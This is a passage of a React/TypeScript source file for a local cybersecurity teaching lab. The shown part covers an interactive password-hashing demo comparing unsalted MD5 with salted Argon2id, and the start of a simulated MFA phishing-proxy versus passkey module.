import { useState, useEffect, useRef, useMemo } from 'react';
import {
  Shield,
  ShieldAlert,
  ShieldCheck,
  Key,
  Lock,
  Unlock,
  Terminal,
  Activity,
  AlertTriangle,
  CheckCircle2,
  RefreshCw,
  Play,
  Square,
  Globe,
  Smartphone,
  Cpu,
  Database,
  ArrowRight,
  ArrowLeftRight,
  Zap,
  Eye,
  EyeOff,
  Award,
  Plane,
  Server,
  FileCode2,
  Cookie,
  Bug,
  Cloud,
  CloudOff,
  Crosshair,
  Search,
  Wrench,
  Check
} from 'lucide-react';

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

type ModuleId = 'module1' | 'module2' | 'module3' | 'module4' | 'module5' | 'module6';
type MfaMethod = 'sms' | 'totp' | 'webauthn';

interface LabCompletionState {
  m1CrackTested: boolean;
  m1Hardened: boolean;
  m2PhishTested: boolean;
  m2FidoBlocked: boolean;
  m3AttackBlocked: boolean;
  m3TravelerSafe: boolean;
  m4JwtBlocked: boolean;
  m4CookieBlocked: boolean;
  m5BucketSecured: boolean;
  m5IamHardened: boolean;
  m6SqlPatched: boolean;
  m6PortClosed: boolean;
}

// ============================================================================
// CRYPTOGRAPHIC & SIMULATION UTILITIES
// ============================================================================

function simulateFastHexHash(input: string, length: 32 | 64 = 32): string {
  if (!input) return 'd41d8cd98f00b204e9800998ecf8427e'.slice(0, length);
  let h1 = 0xdeadbeef;
  let h2 = 0x41c6ce57;
  let h3 = 0x1b873593;
  let h4 = 0x85ebca6b;

  for (let i = 0; i < input.length; i++) {
    const ch = input.charCodeAt(i);
    h1 = Math.imul(h1 ^ ch, 2654435761);
    h2 = Math.imul(h2 ^ ch, 1597334677);
    h3 = Math.imul(h3 ^ (ch << 3), 2246822519);
    h4 = Math.imul(h4 ^ (ch >> 1), 3266489917);
  }

  h1 = Math.imul(h1 ^ (h1 >>> 16), 2246822507) ^ Math.imul(h2 ^ (h2 >>> 13), 3266489909);
  h2 = Math.imul(h2 ^ (h2 >>> 16), 2246822507) ^ Math.imul(h1 ^ (h1 >>> 13), 3266489909);
  h3 = Math.imul(h3 ^ (h3 >>> 16), 2246822507) ^ Math.imul(h4 ^ (h4 >>> 13), 3266489909);
  h4 = Math.imul(h4 ^ (h4 >>> 16), 2246822507) ^ Math.imul(h3 ^ (h3 >>> 13), 3266489909);

  const hex =
    (h1 >>> 0).toString(16).padStart(8, '0') +
    (h2 >>> 0).toString(16).padStart(8, '0') +
    (h3 >>> 0).toString(16).padStart(8, '0') +
    (h4 >>> 0).toString(16).padStart(8, '0');

  return length === 32 ? hex : hex + hex.split('').reverse().join('');
}

function generateRandomSalt(length = 16): string {
  const chars = './ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

function simulateArgon2Hash(password: string, salt: string, costFactor: number): string {
  const rawHex = simulateFastHexHash(`${salt}:${costFactor}:${password || 'empty'}`, 64);
  const b64Chars = './ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let digest = '';
  for (let i = 0; i < 24; i++) {
    const idx = parseInt(rawHex.slice(i * 2, i * 2 + 2), 16) % b64Chars.length;
    digest += b64Chars[idx];
  }
  const memKiB = Math.pow(2, Math.min(17, costFactor + 5));
  return `$argon2id$m=${memKiB},t=${costFactor}$${salt}$${digest}`;
}

function analyzePassword(password: string, costFactor: number) {
  if (!password) {
    return { entropyBits: 0, label: 'Empty', fastTime: '0s', slowTime: '0s', isCommon: false };
  }
  const common = ['password', '123456', 'qwerty', 'summer2024!', 'welcome123!', 'admin', 'password123'];
  const isCommon = common.includes(password.toLowerCase());

  let pool = 0;
  if (/[a-z]/.test(password)) pool += 26;
  if (/[A-Z]/.test(password)) pool += 26;
  if (/[0-9]/.test(password)) pool += 10;
  if (/[^a-zA-Z0-9]/.test(password)) pool += 33;

  const words = password.trim().split(/[\s\-_]+/).filter(Boolean).length;
  let entropyBits = Math.round(password.length * Math.log2(Math.max(1, pool)));
  if (words >= 4 && password.length >= 16) entropyBits = Math.max(entropyBits, words * 13);
  if (isCommon) entropyBits = Math.min(entropyBits, 18);

  const keyspace = isCommon ? 500 : Math.pow(2, Math.min(entropyBits, 100));
  const fastSeconds = keyspace / 2 / 1e11;
  const slowSeconds = keyspace / 2 / Math.max(1, 200000 / Math.pow(2, costFactor - 8));

  const fmt = (s: number) => {
    if (s < 0.01) return 'Instant (< 10 ms)';
    if (s < 60) return `${s.toFixed(1)} seconds`;
    if (s < 3600) return `${(s / 60).toFixed(1)} minutes`;
    if (s < 86400) return `${(s / 3600).toFixed(1)} hours`;
    if (s < 31536000) return `${(s / 86400).toFixed(1)} days`;
    const yrs = s / 31536000;
    return yrs > 1e6 ? 'Millions of years' : `${Math.round(yrs).toLocaleString()} years`;
  };

  return {
    entropyBits,
    label: entropyBits >= 65 ? 'Strong Passphrase' : entropyBits >= 40 ? 'Moderate' : 'Weak / Easily Cracked',
    fastTime: fmt(fastSeconds),
    slowTime: fmt(slowSeconds),
    isCommon
  };
}

function encodeBase64Url(obj: Record<string, unknown>): string {
  return btoa(JSON.stringify(obj)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

// ============================================================================
// MAIN APPLICATION COMPONENT
// ============================================================================

export default function App() {
  const [activeTab, setActiveTab] = useState<ModuleId>('module1');

  const [progress, setProgress] = useState<LabCompletionState>({
    m1CrackTested: false,
    m1Hardened: false,
    m2PhishTested: false,
    m2FidoBlocked: false,
    m3AttackBlocked: false,
    m3TravelerSafe: false,
    m4JwtBlocked: false,
    m4CookieBlocked: false,
    m5BucketSecured: false,
    m5IamHardened: false,
    m6SqlPatched: false,
    m6PortClosed: false
  });

  const completedCount = Object.values(progress).filter(Boolean).length;
  const totalTasks = Object.keys(progress).length;
  const score = Math.round((completedCount / totalTasks) * 100);

  const markProgress = (key: keyof LabCompletionState) => {
    setProgress((prev) => (prev[key] ? prev : { ...prev, [key]: true }));
  };

  const navItems: {
    id: ModuleId;
    num: string;
    label: string;
    done: boolean;
    icon: React.ReactNode;
  }[] = [
    {
      id: 'module1',
      num: '01',
      label: 'Password Hashing',
      done: progress.m1CrackTested && progress.m1Hardened,
      icon: <Database className="w-4 h-4" />
    },
    {
      id: 'module2',
      num: '02',
      label: 'MFA & Phishing',
      done: progress.m2PhishTested && progress.m2FidoBlocked,
      icon: <ArrowLeftRight className="w-4 h-4" />
    },
    {
      id: 'module3',
      num: '03',
      label: 'Login Rate-Limiting',
      done: progress.m3AttackBlocked && progress.m3TravelerSafe,
      icon: <Activity className="w-4 h-4" />
    },
    {
      id: 'module4',
      num: '04',
      label: 'JWT & Cookies',
      done: progress.m4JwtBlocked && progress.m4CookieBlocked,
      icon: <FileCode2 className="w-4 h-4" />
    },
    {
      id: 'module5',
      num: '05',
      label: 'Cloud Security',
      done: progress.m5BucketSecured && progress.m5IamHardened,
      icon: <Cloud className="w-4 h-4" />
    },
    {
      id: 'module6',
      num: '06',
      label: 'Penetration Testing',
      done: progress.m6SqlPatched && progress.m6PortClosed,
      icon: <Crosshair className="w-4 h-4" />
    }
  ];

  return (
    <div className="min-h-screen bg-slate-950 text-slate-100 font-sans selection:bg-cyan-500/30 selection:text-cyan-200 flex flex-col">
      {/* TOP HEADER */}
      <header className="border-b border-slate-800 bg-slate-900/95 backdrop-blur-md sticky top-0 z-30">
        <div className="max-w-6xl mx-auto px-4 sm:px-6 py-3 flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3">
          <div className="flex items-center gap-3">
            <div className="h-10 w-10 rounded-xl bg-cyan-500/15 border border-cyan-500/40 flex items-center justify-center text-cyan-400">
              <Shield className="w-6 h-6" />
            </div>
            <div>
              <div className="flex items-center gap-2">
                <h1 className="text-base sm:text-lg font-bold tracking-tight text-white">
                  Cybersecurity Hands-On Lab
                </h1>
                <span className="px-2 py-0.5 text-[11px] font-mono rounded bg-emerald-500/10 text-emerald-400 border border-emerald-500/30">
                  auth-lab.local
                </span>
              </div>
              <p className="text-xs text-slate-400">
                Visual Interactive Sandbox: Authentication, Cloud Defense &amp; Ethical Hacking
              </p>
            </div>
          </div>

          {/* Progress Tracker */}
          <div className="flex items-center gap-3 bg-slate-950 border border-slate-800 rounded-xl px-3.5 py-2">
            <Award className={`w-5 h-5 ${score === 100 ? 'text-emerald-400' : 'text-amber-400'}`} />
            <div>
              <div className="text-[10px] uppercase tracking-wider text-slate-400 font-semibold">
                Lab Mastery
              </div>
              <div className="flex items-center gap-2">
                <span className="font-mono text-sm font-bold text-white">{score}%</span>
                <span className="text-xs text-slate-400">
                  ({completedCount}/{totalTasks} tasks)
                </span>
              </div>
            </div>
            <div className="w-24 h-2 bg-slate-800 rounded-full overflow-hidden">
              <div
                className={`h-full transition-all duration-500 ${
                  score === 100 ? 'bg-emerald-500' : 'bg-cyan-500'
                }`}
                style={{ width: `${score}%` }}
              />
            </div>
          </div>
        </div>

        {/* NAVIGATION TABS */}
        <nav className="max-w-6xl mx-auto px-4 sm:px-6 flex overflow-x-auto border-t border-slate-800/80">
          {navItems.map((item) => {
            const active = activeTab === item.id;
            return (
              <button
                key={item.id}
                onClick={() => setActiveTab(item.id)}
                className={`flex items-center gap-2 px-3.5 py-3 text-xs sm:text-sm font-medium border-b-2 transition-colors whitespace-nowrap ${
                  active
                    ? 'border-cyan-400 text-cyan-300 bg-cyan-500/5'
                    : 'border-transparent text-slate-400 hover:text-slate-200 hover:bg-slate-800/40'
                }`}
              >
                {item.icon}
                <span className="font-mono text-[11px] opacity-70">{item.num}.</span>
                <span>{item.label}</span>
                {item.done && <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400" />}
              </button>
            );
          })}
        </nav>
      </header>

      {/* ACTIVE LAB WORKSPACE */}
      <main className="flex-1 max-w-6xl w-full mx-auto px-4 sm:px-6 py-6">
        {activeTab === 'module1' && (
          <LabOnePasswordHashing progress={progress} onMarkProgress={markProgress} />
        )}
        {activeTab === 'module2' && (
          <LabTwoMfaPhishing progress={progress} onMarkProgress={markProgress} />
        )}
        {activeTab === 'module3' && (
          <LabThreeRateLimiting progress={progress} onMarkProgress={markProgress} />
        )}
        {activeTab === 'module4' && (
          <LabFourJwtCookies progress={progress} onMarkProgress={markProgress} />
        )}
        {activeTab === 'module5' && (
          <LabFiveCloudSecurity progress={progress} onMarkProgress={markProgress} />
        )}
        {activeTab === 'module6' && (
          <LabSixPenetrationTesting progress={progress} onMarkProgress={markProgress} />
        )}
      </main>

      {/* FOOTER */}
      <footer className="border-t border-slate-800 bg-slate-900/60 py-3 px-4 sm:px-6 text-xs text-slate-400">
        <div className="max-w-6xl mx-auto flex flex-col sm:flex-row items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Terminal className="w-3.5 h-3.5 text-cyan-400" />
            <span>Safe Educational Sandbox — All attacks &amp; defenses run locally in your browser.</span>
          </div>
          <span className="font-mono text-[11px] text-slate-500">OWASP Top 10 &amp; Cloud Security Lab</span>
        </div>
      </footer>
    </div>
  );
}

// ============================================================================
// SHARED UI HELPER: 3-STEP GUIDED HEADER & OBJECTIVE PILLS
// ============================================================================

function LabHeaderCard({
  badge,
  title,
  subtitle,
  steps,
  objectives
}: {
  badge: string;
  title: string;
  subtitle: string;
  steps: [string, string, string];
  objectives: { label: string; done: boolean }[];
}) {
  return (
    <div className="bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
      <div className="flex flex-col lg:flex-row lg:items-center justify-between gap-4">
        <div className="space-y-1">
          <div className="text-cyan-400 text-xs font-mono uppercase tracking-wider">{badge}</div>
          <h2 className="text-xl sm:text-2xl font-bold text-white">{title}</h2>
          <p className="text-xs sm:text-sm text-slate-400 max-w-2xl">{subtitle}</p>
        </div>

        {/* 2 Simple Objectives */}
        <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 space-y-1.5 min-w-[260px]">
          <div className="text-[11px] font-bold uppercase tracking-wider text-slate-400">
            Lab Goals
          </div>
          {objectives.map((obj, idx) => (
            <div key={idx} className="flex items-center gap-2 text-xs">
              {obj.done ? (
                <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
              ) : (
                <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
              )}
              <span className={obj.done ? 'text-emerald-200 font-medium' : 'text-slate-400'}>
                {obj.label}
              </span>
            </div>
          ))}
        </div>
      </div>

      {/* 3-Step Visual Guide Bar */}
      <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5 pt-1">
        {steps.map((stepText, idx) => (
          <div
            key={idx}
            className="flex items-center gap-2.5 bg-slate-950/80 border border-slate-800/90 rounded-lg px-3 py-2 text-xs"
          >
            <span className="w-5 h-5 rounded-full bg-cyan-500/20 text-cyan-300 border border-cyan-500/40 font-mono font-bold flex items-center justify-center shrink-0 text-[11px]">
              {idx + 1}
            </span>
            <span className="text-slate-300">{stepText}</span>
          </div>
        ))}
      </div>
    </div>
  );
}

// ============================================================================
// LAB 01: PASSWORD HASHING & SALTING
// ============================================================================

function LabOnePasswordHashing({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [password, setPassword] = useState<string>('Summer2024!');
  const [showPassword, setShowPassword] = useState<boolean>(true);
  const [costFactor, setCostFactor] = useState<number>(12);
  const [aliceSalt, setAliceSalt] = useState<string>('R9h/cIPz0gi.URNN');
  const [bobSalt, setBobSalt] = useState<string>('7v3kL9pQ2xR8mN5w');

  const [crackResult, setCrackResult] = useState<'idle' | 'running' | 'done'>('idle');

  const stats = useMemo(() => analyzePassword(password, costFactor), [password, costFactor]);
  const md5Hash = simulateFastHexHash(password, 32);
  const aliceArgon = simulateArgon2Hash(password, aliceSalt, costFactor);
  const bobArgon = simulateArgon2Hash(password, bobSalt, costFactor);

  useEffect(() => {
    if (costFactor >= 12 && stats.entropyBits >= 65) {
      onMarkProgress('m1Hardened');
    }
  }, [costFactor, stats.entropyBits, onMarkProgress]);

  const runCrackDemo = () => {
    setCrackResult('running');
    onMarkProgress('m1CrackTested');
    setTimeout(() => {
      setCrackResult('done');
    }, 700);
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 01 // Password Storage & Cryptography"
        title="Why Websites Must Salt & Slow-Hash Passwords"
        subtitle="Alice and Bob both picked the exact same password. Compare what happens when a database stores fast MD5 hashes versus salted Argon2id hashes."
        steps={[
          'Click "Run GPU Crack Test" to see MD5 break instantly',
          'Pick a 4-word passphrase & set Argon2id cost ≥ 12',
          'Observe Alice & Bob getting completely unique hashes'
        ]}
        objectives={[
          { label: 'Run the GPU crack test', done: progress.m1CrackTested },
          { label: 'Use strong passphrase (≥65 bits) + Cost ≥12', done: progress.m1Hardened }
        ]}
      />

      {/* INTERACTIVE SVG ARCHITECTURE DIAGRAM */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2 flex items-center justify-between">
          <span>Live Cryptographic Pipeline Diagram</span>
          <span className="text-cyan-400">Same Password Input → Two Storage Designs</span>
        </div>
        <svg viewBox="0 0 860 210" className="w-full h-auto max-h-56 select-none">
          <defs>
            <marker id="arrow-rose" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="#f43f5e" />
            </marker>
            <marker id="arrow-emerald" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="#10b981" />
            </marker>
          </defs>

          {/* Left: Alice & Bob Inputs */}
          <rect x="16" y="24" width="160" height="62" rx="10" fill="#0f172a" stroke="#38bdf8" strokeWidth="1.5" />
          <text x="96" y="48" textAnchor="middle" fill="#7dd3fc" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Alice's Password
          </text>
          <text x="96" y="68" textAnchor="middle" fill="#e2e8f0" fontSize="11" fontFamily="monospace">
            "{password.slice(0, 14) || 'empty'}"
          </text>

          <rect x="16" y="124" width="160" height="62" rx="10" fill="#0f172a" stroke="#38bdf8" strokeWidth="1.5" />
          <text x="96" y="148" textAnchor="middle" fill="#7dd3fc" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Bob's Password
          </text>
          <text x="96" y="168" textAnchor="middle" fill="#e2e8f0" fontSize="11" fontFamily="monospace">
            "{password.slice(0, 14) || 'empty'}"
          </text>

          {/* Top Track: Unsafe MD5 */}
          <line x1="176" y1="55" x2="268" y2="55" stroke="#f43f5e" strokeWidth="2" markerEnd="url(#arrow-rose)" />
          <rect x="275" y="24" width="210" height="62" rx="10" fill="#1f121d" stroke="#f43f5e" strokeWidth="1.5" />
          <text x="380" y="48" textAnchor="middle" fill="#fda4af" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Fast MD5 (No Salt)
          </text>
          <text x="380" y="68" textAnchor="middle" fill="#f43f5e" fontSize="11" fontFamily="monospace">
            100 Billion guesses/sec
          </text>

          <line x1="485" y1="55" x2="568" y2="55" stroke="#f43f5e" strokeWidth="2" markerEnd="url(#arrow-rose)" />
          <rect x="575" y="20" width="268" height="70" rx="10" fill="#1f121d" stroke="#f43f5e" strokeWidth="1.5" />
          <text x="709" y="42" textAnchor="middle" fill="#fda4af" fontSize="11" fontWeight="bold" fontFamily="monospace">
            IDENTICAL HASHES LEAKED!
          </text>
          <text x="709" y="60" textAnchor="middle" fill="#fecdd3" fontSize="10" fontFamily="monospace">
            Alice: {md5Hash.slice(0, 18)}...
          </text>
          <text x="709" y="76" textAnchor="middle" fill="#fecdd3" fontSize="10" fontFamily="monospace">
            Bob:   {md5Hash.slice(0, 18)}...
          </text>

          {/* Bottom Track: Safe Argon2id + Salt */}
          <line x1="176" y1="155" x2="268" y2="155" stroke="#10b981" strokeWidth="2" markerEnd="url(#arrow-emerald)" />
          <rect x="275" y="124" width="210" height="62" rx="10" fill="#06281e" stroke="#10b981" strokeWidth="1.5" />
          <text x="380" y="148" textAnchor="middle" fill="#6ee7b7" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Argon2id + Unique Salt
          </text>
          <text x="380" y="168" textAnchor="middle" fill="#34d399" fontSize="11" fontFamily="monospace">
            Cost={costFactor} (Slow &amp; Memory-Hard)
          </text>

          <line x1="485" y1="155" x2="568" y2="155" stroke="#10b981" strokeWidth="2" markerEnd="url(#arrow-emerald)" />
          <rect x="575" y="120" width="268" height="70" rx="10" fill="#06281e" stroke="#10b981" strokeWidth="1.5" />
          <text x="709" y="142" textAnchor="middle" fill="#6ee7b7" fontSize="11" fontWeight="bold" fontFamily="monospace">
            COMPLETELY DIFFERENT HASHES
          </text>
          <text x="709" y="160" textAnchor="middle" fill="#a7f3d0" fontSize="10" fontFamily="monospace">
            Alice: {aliceArgon.slice(0, 22)}...
          </text>
          <text x="709" y="176" textAnchor="middle" fill="#a7f3d0" fontSize="10" fontFamily="monospace">
            Bob:   {bobArgon.slice(0, 22)}...
          </text>
        </svg>
      </div>

      {/* SIMPLE CONTROLS & COMPARISON */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* Left: Password & Cost Controls */}
        <div className="lg:col-span-5 bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="space-y-2">
            <label className="text-xs font-bold uppercase tracking-wider text-slate-300 flex items-center gap-2">
              <Key className="w-4 h-4 text-cyan-400" />
              Test Password (Shared by Alice &amp; Bob)
            </label>
            <div className="relative">
              <input
                type={showPassword ? 'text' : 'password'}
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  setCrackResult('idle');
                }}
                className="w-full bg-slate-950 border border-slate-700 focus:border-cyan-400 rounded-xl px-4 py-2.5 pr-10 font-mono text-sm text-cyan-200 outline-none"
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-400 hover:text-white"
              >
                {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
              </button>
            </div>

            {/* Quick Presets */}
            <div className="flex flex-wrap gap-1.5 pt-1">
              {[
                { label: 'Weak ("Summer2024!")', val: 'Summer2024!' },
                { label: '4-Word Passphrase', val: 'correct-horse-battery-staple' }
              ].map((p) => (
                <button
                  key={p.label}
                  onClick={() => {
                    setPassword(p.val);
                    setCrackResult('idle');
                  }}
                  className="px-2.5 py-1 text-xs font-mono rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-200 border border-slate-700"
                >
                  {p.label}
                </button>
              ))}
            </div>
          </div>

          {/* Entropy Readout */}
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 space-y-1.5">
            <div className="flex justify-between text-xs">
              <span className="text-slate-400">Password Strength:</span>
              <span className={stats.entropyBits >= 65 ? 'text-emerald-400 font-bold' : 'text-amber-400 font-bold'}>
                {stats.label} ({stats.entropyBits} bits)
              </span>
            </div>
            <div className="w-full h-2 bg-slate-900 rounded-full overflow-hidden">
              <div
                className={`h-full transition-all ${stats.entropyBits >= 65 ? 'bg-emerald-500' : 'bg-amber-500'}`}
                style={{ width: `${Math.min(100, (stats.entropyBits / 90) * 100)}%` }}
              />
            </div>
          </div>

          {/* Argon2id Cost Slider */}
          <div className="space-y-1.5">
            <div className="flex justify-between text-xs">
              <span className="text-slate-300 font-semibold">Argon2id Slowdown Cost</span>
              <span className="font-mono text-emerald-400 font-bold">Cost = {costFactor}</span>
            </div>
            <input
              type="range"
              min={8}
              max={15}
              value={costFactor}
              onChange={(e) => setCostFactor(Number(e.target.value))}
              className="w-full accent-emerald-400 cursor-pointer"
            />
            <div className="flex justify-between text-[11px] text-slate-500 font-mono">
              <span>8 (Fast)</span>
              <span>12 (Recommended)</span>
              <span>15 (Ultra-Slow)</span>
            </div>
          </div>

          <button
            onClick={runCrackDemo}
            className="w-full py-2.5 px-4 rounded-xl bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs sm:text-sm flex items-center justify-center gap-2 transition-colors"
          >
            <Cpu className="w-4 h-4" />
            Run GPU Crack Test
          </button>
        </div>

        {/* Right: Side-by-Side Database Output */}
        <div className="lg:col-span-7 grid grid-cols-1 sm:grid-cols-2 gap-4">
          {/* Vulnerable MD5 Card */}
          <div className="bg-slate-900 border border-rose-500/40 rounded-2xl p-4 flex flex-col justify-between space-y-3">
            <div className="space-y-2">
              <div className="flex items-center gap-2 text-rose-400 font-bold text-sm">
                <ShieldAlert className="w-4 h-4" />
                <span>Legacy DB: Unsalted MD5</span>
              </div>
              <p className="text-xs text-slate-400">
                Without a random salt, Alice and Bob produce the <strong>exact same hash</strong>.
              </p>
              <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-[11px] space-y-2">
                <div>
                  <span className="text-slate-500">alice:</span>
                  <div className="text-rose-300 break-all">{md5Hash}</div>
                </div>
                <div>
                  <span className="text-slate-500">bob:</span>
                  <div className="text-rose-300 break-all">{md5Hash}</div>
                </div>
              </div>
            </div>

            <div className="bg-rose-950/30 border border-rose-500/30 rounded-xl p-3 text-xs">
              <div className="text-rose-300 font-semibold">Estimated GPU Crack Time:</div>
              <div className="font-mono text-sm font-bold text-white mt-0.5">{stats.fastTime}</div>
              {crackResult === 'done' && (
                <div className="text-[11px] text-rose-400 mt-1 font-mono">
                  CRACKED! Plaintext "{password}" recovered.
                </div>
              )}
            </div>
          </div>

          {/* Hardened Argon2id Card */}
          <div className="bg-slate-900 border border-emerald-500/40 rounded-2xl p-4 flex flex-col justify-between space-y-3">
            <div className="space-y-2">
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2 text-emerald-400 font-bold text-sm">
                  <ShieldCheck className="w-4 h-4" />
                  <span>Modern DB: Salted Argon2id</span>
                </div>
                <button
                  onClick={() => {
                    setAliceSalt(generateRandomSalt(16));
                    setBobSalt(generateRandomSalt(16));
                  }}
                  className="text-[11px] font-mono px-2 py-0.5 rounded bg-slate-800 hover:bg-slate-700 text-slate-300 flex items-center gap-1"
                >
                  <RefreshCw className="w-3 h-3" /> New Salts
                </button>
              </div>
              <p className="text-xs text-slate-400">
                Unique random salts make Alice and Bob's stored hashes completely different.
              </p>
              <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-[11px] space-y-2">
                <div>
                  <span className="text-slate-500">alice (salt={aliceSalt.slice(0, 6)}..):</span>
                  <div className="text-emerald-300 break-all">{aliceArgon}</div>
                </div>
                <div>
                  <span className="text-slate-500">bob (salt={bobSalt.slice(0, 6)}..):</span>
                  <div className="text-emerald-300 break-all">{bobArgon}</div>
                </div>
              </div>
            </div>

            <div className="bg-emerald-950/30 border border-emerald-500/30 rounded-xl p-3 text-xs">
              <div className="text-emerald-300 font-semibold">Estimated GPU Crack Time:</div>
              <div className="font-mono text-sm font-bold text-white mt-0.5">{stats.slowTime}</div>
              {crackResult === 'done' && (
                <div className="text-[11px] text-emerald-400 mt-1 font-mono">
                  {stats.isCommon
                    ? 'Warning: Common passwords still fail—use a passphrase!'
                    : 'SAFE! GPU rig throttled by Argon2id memory cost.'}
                </div>
              )}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// LAB 02: MFA & PHISHING PROXY SIMULATOR
// ============================================================================

function LabTwoMfaPhishing({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [mfaType, setMfaType] = useState<MfaMethod>('totp');
  const [isPhishingSite, setIsPhishingSite] = useState<boolean>(true);
  const [tested, setTested] = useState<boolean>(false);

  const isBlocked = !isPhishingSite || mfaType === 'webauthn';

  const runLogin = () => {
    setTested(true);
    if (isPhishingSite) {
      if (mfaType === 'webauthn') {
        onMarkProgress('m2FidoBlocked');
      } else {
        onMarkProgress('m2PhishTested');
      }
    }
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 02 // Multifactor Authentication & Phishing"
        title="How Phishing Proxies Bypass 6-Digit Codes — And How Passkeys Stop Them"
        subtitle="Real-time phishing sites sit between you and the real login page, forwarding your SMS or Authenticator code in milliseconds. FIDO2 Passkeys check the website domain automatically."
        steps={[
          'Select "SMS Code" or "Authenticator App" on the Fake Site and click Login',
          'Switch MFA to "FIDO2 Passkey" and click Login again',
          'See how the Passkey detects the fake domain and blocks theft'
        ]}
        objectives={[
          { label: 'See SMS or Authenticator relayed by fake site', done: progress.m2PhishTested },
          { label: 'Block fake site using FIDO2 Passkey', done: progress.m2FidoBlocked }
        ]}
      />

      {/* INTERACTIVE SVG NETWORK FLOW DIAGRAM */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2 flex items-center justify-between">
          <span>Live Authentication Traffic Flow</span>
          <span className={isPhishingSite ? 'text-rose-400' : 'text-emerald-400'}>
            {isPhishingSite ? 'Target: Fake Lookalike Site (auth-lab-sso.example)' : 'Target: Official Site (sso.auth-lab.local)'}
          </span>
        </div>
        <svg viewBox="0 0 860 175" className="w-full h-auto max-h-48 select-none">
          {/* User Node */}
          <rect x="20" y="42" width="170" height="90" rx="12" fill="#0f172a" stroke="#38bdf8" strokeWidth="2" />
          <text x="105" y="75" textAnchor="middle" fill="#7dd3fc" fontSize="13" fontWeight="bold" fontFamily="monospace">
            Employee Browser
          </text>
          <text x="105" y="96" textAnchor="middle" fill="#cbd5e1" fontSize="11" fontFamily="monospace">
            MFA: {mfaType.toUpperCase()}
          </text>
          <text x="105" y="114" textAnchor="middle" fill="#94a3b8" fontSize="10" fontFamily="monospace">
            alice@auth-lab.local
          </text>

          {/* Line 1: User -> Middle */}
          <line
            x1="190"
            y1="87"
            x2="325"
            y2="87"
            stroke={isPhishingSite ? '#f43f5e' : '#10b981'}
            strokeWidth="2.5"
            strokeDasharray={isPhishingSite ? '6,4' : '0'}
          />

          {/* Middle Node: Either Fake Proxy or Direct TLS */}
          {isPhishingSite ? (
            <>
              <rect x="330" y="32" width="210" height="110" rx="12" fill="#23101c" stroke="#f43f5e" strokeWidth="2" />
              <text x="435" y="62" textAnchor="middle" fill="#fda4af" fontSize="12" fontWeight="bold" fontFamily="monospace">
                FAKE PHISHING PROXY
              </text>
              <text x="435" y="82" textAnchor="middle" fill="#f43f5e" fontSize="11" fontFamily="monospace">
                auth-lab-sso.example
              </text>
              <text x="435" y="104" textAnchor="middle" fill="#fecdd3" fontSize="10" fontFamily="monospace">
                {mfaType === 'webauthn'
                  ? 'BLOCKED: Origin mismatch!'
                  : 'Forwards code & steals cookie!'}
              </text>
            </>
          ) : (
            <>
              <rect x="330" y="42" width="210" height="90" rx="12" fill="#06281e" stroke="#10b981" strokeWidth="2" />
              <text x="435" y="76" textAnchor="middle" fill="#6ee7b7" fontSize="12" fontWeight="bold" fontFamily="monospace">
                Direct Encrypted TLS
              </text>
              <text x="435" y="98" textAnchor="middle" fill="#a7f3d0" fontSize="10" fontFamily="monospace">
                No attacker in the middle
              </text>
            </>
          )}

          {/* Line 2: Middle -> Real SSO Server */}
          <line
            x1="540"
            y1="87"
            x2="665"
            y2="87"
            stroke={isPhishingSite && mfaType === 'webauthn' ? '#475569' : isPhishingSite ? '#f43f5e' : '#10b981'}
            strokeWidth="2.5"
          />
          {isPhishingSite && mfaType === 'webauthn' && (
            <text x="602" y="76" textAnchor="middle" fill="#10b981" fontSize="16" fontWeight="bold">
              ✕
            </text>
          )}

          {/* Right Node: Real SSO Server */}
          <rect
            x="670"
            y="42"
            width="170"
            height="90"
            rx="12"
            fill="#0f172a"
